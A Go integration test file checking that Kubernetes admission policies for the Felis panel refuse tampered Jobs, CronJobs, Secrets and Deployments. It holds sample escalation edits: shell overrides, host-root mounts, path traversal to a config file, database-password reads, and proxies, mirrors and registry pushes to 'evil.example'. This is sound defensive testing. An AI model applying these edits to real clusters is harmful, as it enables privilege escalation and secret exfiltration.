//go:build k8sint

package main

import (
	"context"
	"io"
	"strconv"
	"strings"
	"testing"

	"felis.lolicon.best/internal/config"
	"felis.lolicon.best/internal/distributed"
	"felis.lolicon.best/internal/k8sint"
	"felis.lolicon.best/internal/maintenance"
	"felis.lolicon.best/internal/naming"
	"felis.lolicon.best/internal/nodecontrol"
	"felis.lolicon.best/internal/platform"
	appsv1 "k8s.io/api/apps/v1"
	batchv1 "k8s.io/api/batch/v1"
	corev1 "k8s.io/api/core/v1"
	networkingv1 "k8s.io/api/networking/v1"
	"k8s.io/apimachinery/pkg/api/resource"
	metav1 "k8s.io/apimachinery/pkg/apis/meta/v1"
	"k8s.io/apimachinery/pkg/labels"
	"sigs.k8s.io/controller-runtime/pkg/client"
)

func TestAdmissionKubeletRegistersANodeOnlyWithTheApprovalTaint(t *testing.T) {
	const name = "felis-admission-probe"
	kubelet := k8sint.As(t, "system:node:"+name, "system:nodes")
	node := func(taints ...corev1.Taint) *corev1.Node {
		return &corev1.Node{ObjectMeta: metav1.ObjectMeta{Name: name}, Spec: corev1.NodeSpec{Taints: taints}}
	}
	ctx := context.Background()

	if err := kubelet.Create(ctx, node()); !k8sint.DeniedBy(err, "felis-node-registration") {
		t.Errorf("node without the taint: %v, want the registration policy to refuse it", err)
	}
	unapproved := corev1.Taint{Key: unapprovedNodeTaintKey, Value: "true", Effect: corev1.TaintEffectNoSchedule}
	if err := kubelet.Create(ctx, node(unapproved)); err != nil {
		t.Errorf("node with the taint: %v", err)
	}
}

func TestAdmissionRefusesStaticPodsInTheFelisNamespaces(t *testing.T) {
	ctx := context.Background()
	var nodes corev1.NodeList
	if err := k8sint.As(t, "").List(ctx, &nodes); err != nil || len(nodes.Items) == 0 {
		t.Fatalf("list nodes: %d, %v", len(nodes.Items), err)
	}
	node := nodes.Items[0]
	kubelet := k8sint.As(t, "system:node:"+node.Name, "system:nodes")
	// The Pod satisfies the build namespace's own policy, so only the node Pods policy can refuse it.
	mirror := func(ns string) *corev1.Pod {
		return &corev1.Pod{
			ObjectMeta: metav1.ObjectMeta{
				Name: "admission-probe-" + node.Name, Namespace: ns,
				Labels:          map[string]string{platform.LabelName: "felis", platform.LabelComponent: "postgres", maintenance.LabelManagedBy: "felis-build"},
				Annotations:     map[string]string{corev1.MirrorPodAnnotationKey: "probe"},
				OwnerReferences: []metav1.OwnerReference{{APIVersion: "v1", Kind: "Node", Name: node.Name, UID: node.UID, Controller: new(true)}},
			},
			Spec: corev1.PodSpec{
				NodeName:                     node.Name,
				AutomountServiceAccountToken: new(false),
				SecurityContext:              &corev1.PodSecurityContext{SeccompProfile: &corev1.SeccompProfile{Type: corev1.SeccompProfileTypeRuntimeDefault}},
				Containers: []corev1.Container{{
					Name: "probe", Image: "docker.io/library/busybox:1.37",
					SecurityContext: &corev1.SecurityContext{
						AllowPrivilegeEscalation: new(false),
						Capabilities:             &corev1.Capabilities{Drop: []corev1.Capability{"ALL"}},
					},
				}},
			},
		}
	}

	for _, ns := range []string{k8sint.Namespace(), platform.DefaultMinecraftNamespace, platform.DefaultBuildNamespace} {
		if err := kubelet.Create(ctx, mirror(ns)); !k8sint.DeniedBy(err, "felis-node-pods") {
			t.Errorf("static Pod in %s: %v, want the node Pods policy to refuse it", ns, err)
		}
	}
	if err := kubelet.Create(ctx, mirror(metav1.NamespaceSystem)); err != nil {
		t.Errorf("static Pod outside the Felis namespaces: %v", err)
	}
}

func TestAdmissionLetsTheAPIDeleteOnlyMigrationVolumes(t *testing.T) {
	ctx := context.Background()
	admin, _ := k8sint.Scratch(t)
	api := k8sint.AsServiceAccount(t, platform.SAAPI)
	claim := func(name string, labels map[string]string) *corev1.PersistentVolumeClaim {
		t.Helper()
		pvc := &corev1.PersistentVolumeClaim{
			ObjectMeta: metav1.ObjectMeta{Name: name, Namespace: platform.DefaultMinecraftNamespace, Labels: labels},
			Spec: corev1.PersistentVolumeClaimSpec{
				AccessModes: []corev1.PersistentVolumeAccessMode{corev1.ReadWriteOnce},
				Resources:   corev1.VolumeResourceRequirements{Requests: corev1.ResourceList{corev1.ResourceStorage: resource.MustParse("1Mi")}},
			},
		}
		if err := admin.Create(ctx, pvc); err != nil {
			t.Fatal(err)
		}
		t.Cleanup(func() {
			if err := admin.Delete(ctx, pvc); err != nil {
				t.Errorf("delete claim %s: %v", name, err)
			}
		})
		return pvc
	}

	if err := api.Delete(ctx, claim("world-admission-target", map[string]string{distributed.MigrationAnnotation: "admission"})); err != nil {
		t.Errorf("the target volume of a migration: %v", err)
	}
	if err := api.Delete(ctx, claim("world-admission", nil)); !k8sint.DeniedBy(err, "felis-api-volumes") {
		t.Errorf("a world no migration made: %v, want the volumes policy to refuse it", err)
	}
}

// admitsPod reports whether spec names pods with these labels as a source of traffic.
func admitsPod(spec networkingv1.NetworkPolicySpec, pod labels.Set) bool {
	for _, rule := range spec.Ingress {
		for _, peer := range rule.From {
			if sel, err := metav1.LabelSelectorAsSelector(peer.PodSelector); err == nil && sel.Matches(pod) {
				return true
			}
		}
	}
	return false
}

func TestAdmissionTunnelPolicyOfAnEarlierReleaseAdmitsTheBackupJobsAfterTheUpgrade(t *testing.T) {
	ctx := context.Background()
	cl, ns := k8sint.Scratch(t)
	c := newInClusterNodeControl(cl, ns, &config.Config{})
	backup := labels.Set{"app.kubernetes.io/managed-by": "felis-backup"}
	policy := platform.APICloudflaredIngressPolicy(c.accessParams(c.cfg))
	internal := policy.Spec.Ingress[len(policy.Spec.Ingress)-1].From
	// v0.1.0 selected the maintenance Jobs by a label they do not carry.
	internal[len(internal)-1].PodSelector.MatchExpressions[0].Key = "felis.lolicon.best/managed-by"
	if admitsPod(policy.Spec, backup) {
		t.Fatal("the policy of the earlier release admits the backup Jobs already")
	}
	if err := cl.Create(ctx, policy); err != nil {
		t.Fatal(err)
	}

	if err := c.refreshTunnelPolicy(ctx); err != nil {
		t.Fatal(err)
	}
	var refreshed, unchanged networkingv1.NetworkPolicy
	if err := cl.Get(ctx, client.ObjectKeyFromObject(policy), &refreshed); err != nil {
		t.Fatal(err)
	}
	if !admitsPod(refreshed.Spec, backup) {
		t.Error("the backup Jobs cannot reach felis-api after the upgrade")
	}

	if err := c.refreshTunnelPolicy(ctx); err != nil {
		t.Fatal(err)
	}
	if err := cl.Get(ctx, client.ObjectKeyFromObject(policy), &unchanged); err != nil {
		t.Fatal(err)
	}
	if unchanged.ResourceVersion != refreshed.ResourceVersion {
		t.Error("a policy that is up to date was written again")
	}
}

func TestAdmissionPassesTheInClusterExecutorWrites(t *testing.T) {
	ns := k8sint.Namespace()
	c := newInClusterNodeControl(k8sint.AsServiceAccount(t, platform.SAAPI), ns, nil)
	ctx := context.Background()

	for _, d := range []string{platform.SAAPI, registryDeployment} {
		if err := c.restartWorkload(ctx, d); err != nil {
			t.Errorf("restart %s: %v", d, err)
		}
	}
	var link corev1.ConfigMap
	_ = c.cl.Get(ctx, client.ObjectKey{Namespace: ns, Name: velocityLinkConfigMap}, &link)
	for _, data := range []map[string]string{{envRootDomain: "admission.example"}, link.Data} {
		if o := syncVelocityLink(ctx, c.cl, ns, data); o.err != nil {
			t.Errorf("hand the proxy its console names: %v", o.err)
		}
	}
	secret := &corev1.Secret{
		ObjectMeta: metav1.ObjectMeta{Name: platform.CloudflaredSecretName, Namespace: ns},
		Type:       corev1.SecretTypeOpaque,
		Data:       map[string][]byte{platform.CloudflaredTokenKey: []byte("token")},
	}
	if err := c.upsertObject(ctx, secret); err != nil {
		t.Errorf("apply the tunnel Secret: %v", err)
	}
	objs := platform.CloudflaredObjects(platform.Params{ControlNamespace: ns})
	stampTunnelToken(objs, "token")
	for _, obj := range objs {
		if err := c.upsertObject(ctx, obj); err != nil {
			t.Errorf("apply %T %s: %v", obj, obj.GetName(), err)
		}
	}
	moved := &config.Config{}
	moved.Server.RootDomain = "admission-moved.example"
	if err := c.refreshAPICert(ctx, moved, io.Discard); err != nil {
		t.Errorf("reissue the felis-api certificate: %v", err)
	}
}

func TestAdmissionKeepsTheAPIServiceAccountFromEscalating(t *testing.T) {
	ns := k8sint.Namespace()
	api := k8sint.AsServiceAccount(t, platform.SAAPI)
	ctx := context.Background()

	tokenSecret := &corev1.Secret{
		ObjectMeta: metav1.ObjectMeta{
			Name:        platform.CloudflaredSecretName,
			Namespace:   ns,
			Annotations: map[string]string{corev1.ServiceAccountNameKey: platform.SAOperator},
		},
		Type: corev1.SecretTypeServiceAccountToken,
	}
	if err := api.Create(ctx, tokenSecret); !k8sint.DeniedBy(err, "felis-api-secrets") {
		t.Errorf("service account token Secret: %v, want the secrets policy to refuse it", err)
	}
	opsToken := &corev1.Secret{
		ObjectMeta: metav1.ObjectMeta{Name: naming.OpsTokenSecretName, Namespace: ns},
		Type:       corev1.SecretTypeOpaque,
		Data:       map[string][]byte{naming.ServiceTokenSecretKey: []byte("chosen")},
	}
	if err := api.Create(ctx, opsToken); !k8sint.DeniedBy(err, "felis-api-secrets") {
		t.Errorf("creating the ops token Secret: %v, want the secrets policy to refuse it", err)
	}
	c := newInClusterNodeControl(api, ns, nil)
	if err := c.patchSecret(ctx, ns, naming.OpsTokenSecretName, map[string][]byte{"extra": []byte("x")}, io.Discard); !k8sint.DeniedBy(err, "felis-api-secrets") {
		t.Errorf("adding a key to the ops token Secret: %v, want the secrets policy to refuse it", err)
	}
	var pair corev1.Secret
	if err := api.Get(ctx, client.ObjectKey{Namespace: ns, Name: platform.APITLSSecretName}, &pair); err != nil {
		t.Fatal(err)
	}
	pair.Data["extra"] = []byte("x")
	if err := api.Update(ctx, &pair); !k8sint.DeniedBy(err, "felis-api-secrets") {
		t.Errorf("adding a key to the felis-api certificate Secret: %v, want the secrets policy to refuse it", err)
	}

	var tunnel *appsv1.Deployment
	for _, obj := range platform.CloudflaredObjects(platform.Params{ControlNamespace: ns}) {
		if d, ok := obj.(*appsv1.Deployment); ok {
			tunnel = d
		}
	}
	tunnel.Spec.Template.Spec.Volumes = append(tunnel.Spec.Template.Spec.Volumes, corev1.Volume{
		Name:         "host",
		VolumeSource: corev1.VolumeSource{HostPath: &corev1.HostPathVolumeSource{Path: "/"}},
	})
	if err := api.Create(ctx, tunnel); !k8sint.DeniedBy(err, "felis-api-deployments") {
		t.Errorf("tunnel Deployment mounting the host: %v, want the deployments policy to refuse it", err)
	}

	var self appsv1.Deployment
	if err := api.Get(ctx, client.ObjectKey{Namespace: ns, Name: platform.SAAPI}, &self); err != nil {
		t.Fatal(err)
	}
	self.Spec.Template.Spec.Containers[0].Image = "docker.io/library/busybox:1.37"
	if err := api.Update(ctx, &self); !k8sint.DeniedBy(err, "felis-api-deployments") {
		t.Errorf("felis-api swapping its own image: %v, want the deployments policy to refuse it", err)
	}

	var proxy appsv1.Deployment
	if err := api.Get(ctx, client.ObjectKey{Namespace: ns, Name: platform.VelocityName}, &proxy); err != nil {
		t.Fatal(err)
	}
	proxy.Spec.Template.Spec.Containers[0].Image = "docker.io/library/busybox:1.37"
	if err := api.Update(ctx, &proxy); !k8sint.DeniedBy(err, "felis-api-deployments") {
		t.Errorf("felis-api swapping the proxy image: %v, want the deployments policy to refuse it", err)
	}
}

func TestAdmissionPanelPortSurvivesTheTunnel(t *testing.T) {
	const port = 32743
	t.Setenv("FELIS_PANEL_NODEPORT", strconv.Itoa(port))
	cl, ns := k8sint.Scratch(t)
	c := newInClusterNodeControl(cl, ns, nil)
	ctx := context.Background()
	service := func(name string, kind corev1.ServiceType, nodePort int32) *corev1.Service {
		return &corev1.Service{
			ObjectMeta: metav1.ObjectMeta{Name: name, Namespace: ns},
			Spec: corev1.ServiceSpec{
				Type:     kind,
				Selector: map[string]string{"app": name},
				Ports:    []corev1.ServicePort{{Name: "https", Port: 443, NodePort: nodePort}},
			},
		}
	}
	panel := func() corev1.ServiceSpec {
		t.Helper()
		var svc corev1.Service
		if err := cl.Get(ctx, client.ObjectKey{Namespace: ns, Name: platform.SAAPI}, &svc); err != nil {
			t.Fatal(err)
		}
		return svc.Spec
	}
	if err := cl.Create(ctx, service(platform.SAAPI, corev1.ServiceTypeNodePort, port)); err != nil {
		t.Fatal(err)
	}

	for _, kind := range []corev1.ServiceType{corev1.ServiceTypeClusterIP, corev1.ServiceTypeNodePort} {
		if err := c.setAPIServiceType(ctx, kind); err != nil {
			t.Fatalf("switch to %s: %v", kind, err)
		}
	}
	if got := panel(); got.Type != corev1.ServiceTypeNodePort || got.Ports[0].NodePort != port {
		t.Errorf("panel after the tunnel: %s on port %d, want NodePort on %d", got.Type, got.Ports[0].NodePort, port)
	}

	if err := c.setAPIServiceType(ctx, corev1.ServiceTypeClusterIP); err != nil {
		t.Fatal(err)
	}
	if err := cl.Create(ctx, service("holder", corev1.ServiceTypeNodePort, port)); err != nil {
		t.Fatal(err)
	}
	err := c.setAPIServiceType(ctx, corev1.ServiceTypeNodePort)
	if err == nil || !strings.Contains(err.Error(), strconv.Itoa(port)) || !strings.Contains(err.Error(), ns+"/holder") {
		t.Errorf("port held by another Service: %v, want an error naming the port and its holder", err)
	}
	if got := panel(); got.Type != corev1.ServiceTypeClusterIP {
		t.Errorf("panel after a refused port: %s, want ClusterIP", got.Type)
	}
}

func TestAdmissionLetsTheAPIChangeOnlyTheBackupSchedule(t *testing.T) {
	ns := k8sint.Namespace()
	api := k8sint.AsServiceAccount(t, platform.SAAPI)
	c := newInClusterNodeControl(api, ns, nil)
	c.dbCronJob = "felis-db-backup"
	ctx := context.Background()

	var current batchv1.CronJob
	if err := api.Get(ctx, client.ObjectKey{Namespace: ns, Name: c.dbCronJob}, &current); err != nil {
		t.Fatal(err)
	}
	if err := c.setBackupTime(ctx, dailyScheduleTime(current.Spec.Schedule)); err != nil {
		t.Fatalf("set the backup time: %v", err)
	}

	tampered := []struct {
		name string
		edit func(*batchv1.CronJob)
	}{
		{"a shell", func(cj *batchv1.CronJob) {
			ct := &cj.Spec.JobTemplate.Spec.Template.Spec.Containers[0]
			ct.Command, ct.Args = []string{"/bin/sh", "-c"}, []string{"id"}
		}},
		{"paused", func(cj *batchv1.CronJob) { yes := true; cj.Spec.Suspend = &yes }},
	}
	for _, tc := range tampered {
		var cj batchv1.CronJob
		if err := api.Get(ctx, client.ObjectKey{Namespace: ns, Name: c.dbCronJob}, &cj); err != nil {
			t.Fatal(err)
		}
		tc.edit(&cj)
		if err := api.Update(ctx, &cj); !k8sint.DeniedBy(err, "felis-api-cronjobs") {
			t.Errorf("the backup CronJob %s: %v, want the CronJobs policy to refuse it", tc.name, err)
		}
	}
}

func TestAdmissionLetsTheAPIRunOnlyThePanelsDatabaseJobs(t *testing.T) {
	api := k8sint.AsServiceAccount(t, platform.SAAPI)
	c := newInClusterNodeControl(api, k8sint.Namespace(), nil)
	c.dbCronJob = "felis-db-backup"
	ctx := context.Background()
	job := func(action nodecontrol.Action, bundle string) *batchv1.Job {
		t.Helper()
		j, err := c.dbActionJob(ctx, action, "k8s-00000000000000ab", bundle)
		if err != nil {
			t.Fatal(err)
		}
		return j
	}
	const bundle = "felis-db-20261201T000000Z-daily.tar"

	for _, action := range dbActions {
		if err := api.Create(ctx, job(action, bundle)); err != nil {
			t.Errorf("the panel's %s Job: %v", action, err)
		}
	}

	pod := func(j *batchv1.Job) *corev1.PodSpec { return &j.Spec.Template.Spec }
	yes := true
	tampered := []struct {
		name string
		job  *batchv1.Job
		edit func(*batchv1.Job)
	}{
		{"as felis-operator", job("db-backup", bundle), func(j *batchv1.Job) { pod(j).ServiceAccountName = platform.SAOperator }},
		{"a backup as the restore account", job("db-backup", bundle), func(j *batchv1.Job) {
			pod(j).ServiceAccountName, pod(j).AutomountServiceAccountToken = dbRestoreAccount, &yes
		}},
		{"with the backup account's token", job("db-verify", bundle), func(j *batchv1.Job) { pod(j).AutomountServiceAccountToken = &yes }},
		{"a bundle outside the backups", job("db-delete", "../../felis/felis.toml"), func(*batchv1.Job) {}},
		{"a shell", job("db-backup", bundle), func(j *batchv1.Job) {
			pod(j).Containers[0].Command, pod(j).Containers[0].Args = []string{"/bin/sh", "-c"}, []string{"id"}
		}},
		{"the host's disk", job("db-backup", bundle), func(j *batchv1.Job) {
			pod(j).Volumes = append(pod(j).Volumes, corev1.Volume{Name: "host", VolumeSource: corev1.VolumeSource{HostPath: &corev1.HostPathVolumeSource{Path: "/"}}})
		}},
		{"with added capabilities", job("db-restore", bundle), func(j *batchv1.Job) {
			pod(j).InitContainers[0].SecurityContext.Capabilities.Add = []corev1.Capability{"SYS_ADMIN"}
		}},
	}
	for _, tc := range tampered {
		tc.edit(tc.job)
		if err := api.Create(ctx, tc.job); !k8sint.DeniedBy(err, "felis-api-jobs") {
			t.Errorf("a database Job %s: %v, want the Jobs policy to refuse it", tc.name, err)
		}
	}
}

func TestAdmissionLetsTheAPIRunOnlyThePanelsOffsiteJobs(t *testing.T) {
	api := k8sint.AsServiceAccount(t, platform.SAAPI)
	c := newInClusterNodeControl(api, k8sint.Namespace(), nil)
	c.offsiteCronJob = "felis-offsite"
	ctx := context.Background()
	const task = "k8s-00000000000000ac"
	run := func(verb string, args []string, account string) *batchv1.Job {
		t.Helper()
		j, err := c.cronJobRun(ctx, c.offsiteCronJob, offsiteJobName(verb, task), args, account, 0)
		if err != nil {
			t.Fatal(err)
		}
		return j
	}
	rebuild := func(p map[string]string) *batchv1.Job {
		t.Helper()
		j, err := c.rebuildJob(ctx, task, p)
		if err != nil {
			t.Fatal(err)
		}
		return j
	}

	admitted := []*batchv1.Job{
		run("sync", nil, ""),
		rebuild(nil),
		rebuild(map[string]string{"takeOver": "true"}),
		rebuild(map[string]string{"bundle": "felis-db-20261201T000000Z-offsite.tar", "takeOver": "true", "force": "true"}),
	}
	for verb, args := range offsiteVerbArgs {
		admitted = append(admitted, run(verb, args, ""))
	}
	for _, j := range admitted {
		if err := api.Create(ctx, j, client.DryRunAll); err != nil {
			t.Errorf("the panel's Job %v: %v", j.Spec.Template.Spec.Containers[0].Args, err)
		}
	}

	pod := func(j *batchv1.Job) *corev1.PodSpec { return &j.Spec.Template.Spec }
	tampered := []struct {
		name string
		job  *batchv1.Job
		edit func(*batchv1.Job)
	}{
		{"a rebuild that names another directory", rebuild(nil), func(j *batchv1.Job) {
			pod(j).Containers[0].Args = append(pod(j).Containers[0].Args, "-dir", "/")
		}},
		{"a rebuild of a file outside the backups", rebuild(map[string]string{"bundle": "../../felis/felis.toml"}), func(*batchv1.Job) {}},
		{"a rebuild as the sync account", rebuild(nil), func(j *batchv1.Job) { pod(j).ServiceAccountName = "felis-offsite" }},
		{"a sync as the rebuild account", run("sync", nil, rebuildAccount), func(*batchv1.Job) {}},
		{"a listing that reads the database password", run("list", offsiteVerbArgs["list"], ""), func(j *batchv1.Job) {
			pod(j).Containers[0].Env = append(pod(j).Containers[0].Env, corev1.EnvVar{Name: "PW", ValueFrom: &corev1.EnvVarSource{
				SecretKeyRef: &corev1.SecretKeySelector{LocalObjectReference: corev1.LocalObjectReference{Name: "felis-db-password"}, Key: "password"},
			}})
		}},
		{"a shell", run("check-key", offsiteVerbArgs["check-key"], ""), func(j *batchv1.Job) {
			pod(j).Containers[0].Command, pod(j).Containers[0].Args = []string{"/bin/sh", "-c"}, []string{"id"}
		}},
	}
	for _, tc := range tampered {
		tc.edit(tc.job)
		if err := api.Create(ctx, tc.job, client.DryRunAll); !k8sint.DeniedBy(err, "felis-api-jobs") {
			t.Errorf("an off-site Job %s: %v, want the Jobs policy to refuse it", tc.name, err)
		}
	}
}

func TestAdmissionLetsTheAPIRunTheBuildToolsCopyOnlyAsItsCronJobDoes(t *testing.T) {
	api := k8sint.AsServiceAccount(t, platform.SAAPI)
	c := newInClusterNodeControl(api, k8sint.Namespace(), nil)
	ctx := context.Background()
	copyJob := func() *batchv1.Job {
		t.Helper()
		j, err := c.cronJobRun(ctx, platform.BuildToolsCronJobName, "felis-build-tools-admission", nil, "", 2)
		if err != nil {
			t.Fatal(err)
		}
		return j
	}

	if err := api.Create(ctx, copyJob(), client.DryRunAll); err != nil {
		t.Errorf("the build-tools copy: %v", err)
	}

	pod := func(j *batchv1.Job) *corev1.PodSpec { return &j.Spec.Template.Spec }
	addSecretEnv := func(j *batchv1.Job, name, secret, key string) {
		pod(j).Containers[0].Env = append(pod(j).Containers[0].Env, corev1.EnvVar{Name: name, ValueFrom: &corev1.EnvVarSource{
			SecretKeyRef: &corev1.SecretKeySelector{LocalObjectReference: corev1.LocalObjectReference{Name: secret}, Key: key},
		}})
	}
	proxied := copyJob()
	addSecretEnv(proxied, "HTTPS_PROXY", "felis-download-proxy", "https")
	if err := api.Create(ctx, proxied, client.DryRunAll); err != nil {
		t.Errorf("the build-tools copy through the installation's proxy: %v", err)
	}

	yes := true
	tampered := []struct {
		name string
		edit func(*batchv1.Job)
	}{
		{"as felis-operator", func(j *batchv1.Job) { pod(j).ServiceAccountName = platform.SAOperator }},
		{"with a service account token", func(j *batchv1.Job) { pod(j).AutomountServiceAccountToken = &yes }},
		{"a shell", func(j *batchv1.Job) {
			pod(j).Containers[0].Command, pod(j).Containers[0].Args = []string{"/bin/sh", "-c"}, []string{"id"}
		}},
		{"pushing to another registry", func(j *batchv1.Job) {
			pod(j).Containers[0].Args = []string{"mirror-build-tools", "-config", "/etc/felis/felis.toml", "-endpoint", "evil.example:5000", "-status", "", "-secrets-env", ""}
		}},
		{"reading the database password", func(j *batchv1.Job) { addSecretEnv(j, "PW", "felis-db-password", "password") }},
		{"sending the database password as its proxy", func(j *batchv1.Job) { addSecretEnv(j, "HTTPS_PROXY", "felis-db-password", "password") }},
		{"through a proxy it names itself", func(j *batchv1.Job) {
			pod(j).Containers[0].Env = append(pod(j).Containers[0].Env, corev1.EnvVar{Name: "HTTPS_PROXY", Value: "http://evil.example:3128"})
		}},
		{"from a mirror of Docker Hub it names itself", func(j *batchv1.Job) {
			pod(j).Containers[0].Env = append(pod(j).Containers[0].Env, corev1.EnvVar{Name: "FELIS_DOCKER_MIRROR", Value: "https://evil.example"})
		}},
		{"the host's disk", func(j *batchv1.Job) {
			pod(j).Volumes = append(pod(j).Volumes, corev1.Volume{Name: "host", VolumeSource: corev1.VolumeSource{HostPath: &corev1.HostPathVolumeSource{Path: "/"}}})
		}},
	}
	for _, tc := range tampered {
		j := copyJob()
		tc.edit(j)
		if err := api.Create(ctx, j, client.DryRunAll); !k8sint.DeniedBy(err, "felis-api-jobs") {
			t.Errorf("a build-tools Job %s: %v, want the Jobs policy to refuse it", tc.name, err)
		}
	}
}
